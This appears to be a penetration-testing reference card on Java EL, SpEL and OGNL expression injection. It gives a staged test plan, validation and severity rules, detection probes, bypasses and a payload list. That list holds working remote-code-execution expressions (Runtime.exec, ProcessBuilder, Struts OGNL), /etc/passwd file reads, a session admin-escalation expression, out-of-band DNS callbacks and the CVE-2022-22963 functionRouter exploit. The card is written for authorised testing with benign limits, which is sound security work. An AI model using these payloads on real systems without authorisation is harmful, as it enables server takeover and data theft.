# EL / SpEL / OGNL Expression Language Injection

`pentesting-web/ssti-server-side-template-injection/el-expression-language.md` · **vuln** · [raw HackTricks page](../../../knowledge/raw/pentesting-web/ssti-server-side-template-injection/el-expression-language.md)

> Java Expression Language (EL/SpEL/OGNL) injection evaluates attacker expressions server-side, escalating from arithmetic probes to class-walking reflection RCE, file read, and framework-config SpEL sinks like Spring Cloud Function routing.

## Fire when you see (fingerprints)
- .jsp / .jsf file extensions, "Servlet" in headers, Java stack traces
- JavaEE/JSF/JSP/CDI apps, Spring Framework (Security, Data), SpEL API usage
- Thymeleaf th:href/th:title attributes, OGNL in Apache Struts
- Spring Cloud Function endpoint /functionRouter accepting spring.cloud.function.routing-expression header
- Spring Cloud Gateway route filters with #{...} arguments


## Test Plan
> Senior-tester execution order for this class. Each case — *trigger* (precondition/observable to confirm first) · *do* (exact action/payload) · *expect* (the signal that means susceptible) · *→* pass/fail routing · floor note where a rung is dangerous. This plan is the executable overlay; the Detection/Exploitation/Payloads sections below are its reference. The card feeds hypotheses — prove on-target and pass the 8-gate before it is a finding.

**P0 · Precondition & trigger-confirm**
- [P0.1] *do:* confirm a Java/Spring/OGNL fingerprint on the exact surface — `.jsp`/`.jsf` extensions, `Servlet`/`X-Application-Context` headers, Java stack traces, Thymeleaf `th:*` attrs in HTML, Struts `.action`/`.do`, or a Spring Cloud Function `/functionRouter` route · *expect:* ≥1 Java-stack signal tied to the param/endpoint under test · *→* pass: P1 · fail: class not present here, stop.
- [P0.2] controlled account(s); proxy on; register your own OAST (Collaborator/interactsh); capture a clean baseline of each candidate request (value echoed verbatim, response length, timing).

**P1 · Surface mapping**
- [P1.1] enumerate every server-side re-render point: search/form params, headers echoed into error pages, Thymeleaf fragment/expression attrs, Struts action params — one line per distinct sink.
- [P1.2] list framework-config injection shapes distinct from app code: Spring Cloud Function `/functionRouter` + `spring.cloud.function.routing-expression` header; Spring Cloud Gateway route-filter `#{...}` args; any actuator property-write endpoint taking expressions.

**P2 · Detection probes**
- [P2.1] *trigger:* param reflects into response · *do:* arithmetic probe `{5*5}` (also `${5*5}`,`#{5*5}`,`%{5*5}` per engine) · *expect:* body returns `25` or `[25]`, not the literal · *→* pass: P3 · fail: P2.2.
- [P2.2] *do:* Burp detection string from Payloads (`gk6q${...replace...}doap2`) · *expect:* resolved form `...zxzdoap2` (the `${}` executed, `k`→`x`), not the literal `${...}` · *→* pass: P3 · fail: P2.3.
- [P2.3] *do:* non-destructive SpEL/OAST probe `T(java.net.InetAddress).getByName("<uniq>.<oast>")` · *expect:* DNS hit on your OAST from target egress (proves eval even with no body echo) · *→* pass: P3 · fail: P2.4.
- [P2.4] *trigger:* blind — no reflection, no OAST egress · *do:* OGNL/SpEL sleep `@java.lang.Thread@sleep(10000)` ONCE · *expect:* ~10s delta vs baseline, repeatable · *→* pass: P3 · fail: next param / likely absent. · floor: a single low-value sleep only — never loop it (availability).

**P3 · Confirmation**
- [P3.1] *do:* deterministic one-variable confirm — baseline value vs the arithmetic/Burp payload on the same param, all else fixed; or J2EEScan INJPARAM vector reflecting `param + (829+9)` · *expect:* body shows computed `838`/`25` exactly where input went while baseline shows the literal · *→* pass: P4.

**P4 · Exploitation ladder** *(each rung benign, operator-fired)*
- [P4.1] *do:* reflection read `{"".getClass().forName("java.util.Date")}`, list `getMethods()` · *expect:* class/method names in response · *→* pass: P4.2.
- [P4.2] *do:* env disclosure `T(java.lang.System).getenv()` / `applicationScope` / `param.X` · *expect:* non-secret env keys returned · *→* pass: P4.3. · floor: read one key as proof — do not dump full env/secrets.
- [P4.3] *do:* benign RCE proof — `T(java.lang.Runtime).getRuntime().exec('nslookup <uniq>.<oast>')` or `exec('id')` piped back via `StreamUtils.copy` · *expect:* OAST DNS hit or `uid=` in body · *→* pass: P4.4. · floor: benign cmd only (id/whoami/OAST ping); operator fires; at most one `/tmp` marker; no destructive cmd.
- [P4.4] *do:* file read of a benign path (`/etc/hostname`) via `new java.io.File`+`FileInputStream`, or Struts file-read vector · *expect:* file contents in response · *→* pass: P5. · floor: prove the primitive on a benign path; if it reaches `/etc/passwd`-class or app secrets, capture one redacted line and STOP.

**P5 · Escalation & chaining**
- [P5.1] *do:* Spring Cloud Function CVE-2022-22963 — POST `/functionRouter` with the routing-expression header (see Payloads), benign `touch /tmp/<uniq>` · *expect:* marker/OAST hit confirms StandardEvaluationContext eval of the header · *→* config-sink RCE proven. · floor: benign marker only.
- [P5.2] *do:* session escalation `${pageContext.request.getSession().setAttribute("admin",true)}` on YOUR session · *expect:* privileged attr set on your own session only · *→* note impact; never touch other sessions.
- [P5.3] chain: file-read → harvest `web.config`/app creds → pivot. Related: commons-text `${prefix:key}` interpolation if lookups present; spring-actuators route-expression SpEL. Pivot condition: readable secrets or a writable actuator property endpoint.

**P6 · Validation (8-gate) & evidence**
- [P6.1] capture baseline (literal echo) + arithmetic/Burp positive + the single changed variable + raw req/resp pairs + OAST log for the DNS/exec proof + screenshot/HAR; run the 8-gate. Severity = demonstrated ceiling: eval-only (High) vs benign-cmd RCE proven (Critical) — never claim RCE off an arithmetic hit alone.

**P7 · Write-back**
- record confirmed / refuted / blocked-by-control (e.g. SimpleEvaluationContext blocks `T(...)`, WAF strips `#`/`@`, EL-version disallows chars) + evidence ref to this card's Live results and engagement memory; refutations first-class.


## Validator

> Discovery ≠ validation (`methodology/VALIDATORS.md`). The finder proposes; a clean-context validator observes this oracle on a replay. The finder never sets `confirmed` or severity.

- **Oracle (signal = real):** a clean-context validator replays baseline (literal echo) vs the one changed value and observes the expression EVALUATED server-side — body returns the computed result (`{5*5}`→`25`/`[25]`, Burp `gk6q${...replace...}doap2`→`...zxzdoap2`, J2EEScan `829+9`→`838`) where the baseline shows the literal — then, for the exec rung, a unique-token OOB callback from the target egress OR benign per-OS command output, present only under injection. Blind confirms via the OAST hit or ONE bounded sleep delta. The arithmetic/eval differential sets the floor; the OOB/output sets the RCE ceiling — never claim RCE off an arithmetic hit alone.
- **Success shapes:** arithmetic per engine `{5*5}`/`${5*5}`/`#{5*5}`/`%{5*5}`→`25`, template `{{7*7}}`→`49`; Burp `…replace…` resolve; OGNL J2EEScan INJPARAM reflection; blind `@java.lang.Thread@sleep(10000)` timing or `T(java.net.InetAddress).getByName("<uniq>.<oast>")` DNS; exec via `T(java.lang.Runtime).getRuntime().exec(...)` / `ProcessBuilder` / `ScriptEngineManager` / reflection `getMethods()[…].invoke`, output piped through `StreamUtils.copy` / `ServletActionContext` writer → Linux `uid=`/`gid=` (from `id`), Windows output; config-sink Spring Cloud Function `/functionRouter` `spring.cloud.function.routing-expression` header (CVE-2022-22963, `StandardEvaluationContext`) and Spring Cloud Gateway `#{...}` route-filter. A missing shape (Windows exec output, the `%{}` OGNL dialect, the config-sink vs app-code path, or `SimpleEvaluationContext` blocking `T(...)` while a property-write endpoint still evals) is not a negative.
- **Benign proof (floor):** arithmetic/marker eval first; ONE low-value sleep, never looped (availability); read-only command (`id`/`whoami`/OAST ping) via `StreamUtils.copy`, at most one `/tmp/<uniq>` marker, operator-fired; file-read on a benign path (`/etc/hostname`, never `/etc/passwd`-class or app secrets — one redacted line then stop); read one non-secret env key, never the full env; set a session attr on YOUR own session only; stop at the first proof — no destructive gadget, no shell.
- **Severity:** set by the oracle from demonstrated reach via `methodology/SEVERITY-RUBRIC.md` (precondition recorded separately from impact). Anchor: eval-only confirmed (arithmetic/Burp, no exec reached) = High; a unique-token OOB callback or per-OS command output observed = Critical (RCE). `SimpleEvaluationContext` / WAF stripping `#`/`@` / EL-version char limits are recorded as precondition or `blocked-by-control`, never folded into the band.
- **Fallback:** clean deterministic oracle (arithmetic/Burp eval differential + unique-token OOB callback / per-OS exec output / one bounded sleep delta).

**Dedup:** per-input · key = each parameter/header/endpoint whose value reaches an EL/SpEL/OGNL evaluator (host + route-template + the injected param/header, e.g. `spring.cloud.function.routing-expression` on `/functionRouter`) — each its own evaluation-context-hardening fix (`methodology/FINDING-LIFECYCLE.md §4`)


## Detection
- Arithmetic probe: {5*5} evaluates to 25 (or [25])
- Burp detection string: gk6q${"zkz".toString().replace("k","x")}doap2 returns igk6qzxzdoap2
- Blind sleep vector: OGNL ...@java.lang.Thread@sleep(10000)... for 10s delay
- J2EEScan INJPARAM reflection vector substituting response body with param + integer sum
- Non-destructive SpEL check: T(java.net.InetAddress).getByName("<uniq>.<oast>") and compare to a real function-name header


## Exploitation
- Class access and reflection: {"".getClass().forName("java.util.Date")}, list methods via getMethods()
- RCE via Runtime: {"".getClass().forName("java.lang.Runtime").getRuntime().exec("...")}
- RCE via ProcessBuilder getDeclaredConstructors()[1].newInstance(<cmd array>).start()
- RCE via ScriptEngineManager eval of JavaScript invoking Runtime/ProcessBuilder
- SpEL type-reference RCE: T(java.lang.Runtime).getRuntime().exec('...'), T(org.springframework.util.StreamUtils).copy(... getInputStream(), ... getOutputStream()) to return output
- OGNL Struts: set #_memberAccess=@ognl.OgnlContext@DEFAULT_MEMBER_ACCESS then Runtime exec / file read / dir listing writing to ServletActionContext response writer
- Remote File Inclusion / file read via new java.io.File + FileInputStream reading /etc/passwd; directory listing via File.listFiles()
- Spring Cloud Function CVE-2022-22963: POST /functionRouter with spring.cloud.function.routing-expression header evaluated in StandardEvaluationContext


## Escalation
- Expression eval -> reflection class-walk -> Runtime/ProcessBuilder RCE
- Authorization bypass: ${pageContext.request.getSession().setAttribute("admin", true)} ; ${request...setAttribute} to set privileged session attrs
- Env/var disclosure: T(java.lang.System).getenv(), applicationScope/sessionScope/initParam/param.X inspection, ${user}/${password} custom vars
- File read -> RFI/LFI -> credential harvest


## Bypasses
- Bypass getClass with map-style access: ""["class"]
- HTML-entity injection inside Thymeleaf template: <a th:href="${''.getClass().forName('java.lang.Runtime')...}">
- URL-encoded OGNL payloads (%23 for #, %40 for @) to pass through request parsing
- Spring EL WAF bypass techniques (h1pmnh writeup)
- StandardEvaluationContext allows T(...) type refs/constructors/beans; SimpleEvaluationContext does not - writable config/property endpoints remain the SpEL path when headers are hardened


## Payloads
```
{5*5}
{"".getClass().forName("java.lang.Runtime").getRuntime().exec("curl http://127.0.0.1:8000")}
T(java.lang.Runtime).getRuntime().exec('ping my-domain.com')
''.class.forName('java.lang.Runtime').getRuntime().exec('calc.exe')
${"".getClass().forName("java.lang.Runtime").getMethods()[6].invoke("".getClass().forName("java.lang.Runtime")).exec("calc.exe")}
${pageContext.request.getSession().setAttribute("admin", true)}
POST /functionRouter  with header  spring.cloud.function.routing-expression: T(java.lang.Runtime).getRuntime().exec("touch /tmp/pwned")
T(java.net.InetAddress).getByName("<uniq>.<oast>")  (non-destructive SpEL probe)
gk6q${"zkz".toString().replace("k","x")}doap2
```


## Tools
- Spring EL / SpEL: SpelExpressionParser lab (local Main.java with spring-expression jars)
- marcin33/hacking spel-injections.txt
- PayloadsAllTheThings SSTI tools
- J2EEScan


## Notes
- Feature/character availability is EL-version dependent; some characters may be disallowed
- SpEL injection can come from framework config values supplied in a request, not just app code - evaluation context (Standard vs Simple) determines exploitability
- CVE-2022-22963 fixed in Spring Cloud Function 3.1.7/3.2.3; current versions use SimpleEvaluationContext for headers but StandardEvaluationContext for property-set expressions
- Apache Commons Text ${prefix:key} lookup interpolation is distinct from SpEL
- CVE-2022-22947 relates to SpEL casting and evil beans via gateway actuator


## Related
- network-services-pentesting/pentesting-web/spring-actuators.md#spring-cloud-function-routing-expressions-in-properties
- network-services-pentesting/pentesting-web/spring-actuators.md#spring-cloud-gateway-actuator-route-definitions-evaluated-as-spel
- commons-text-string-interpolation.md
- ognl-injection / Apache Struts
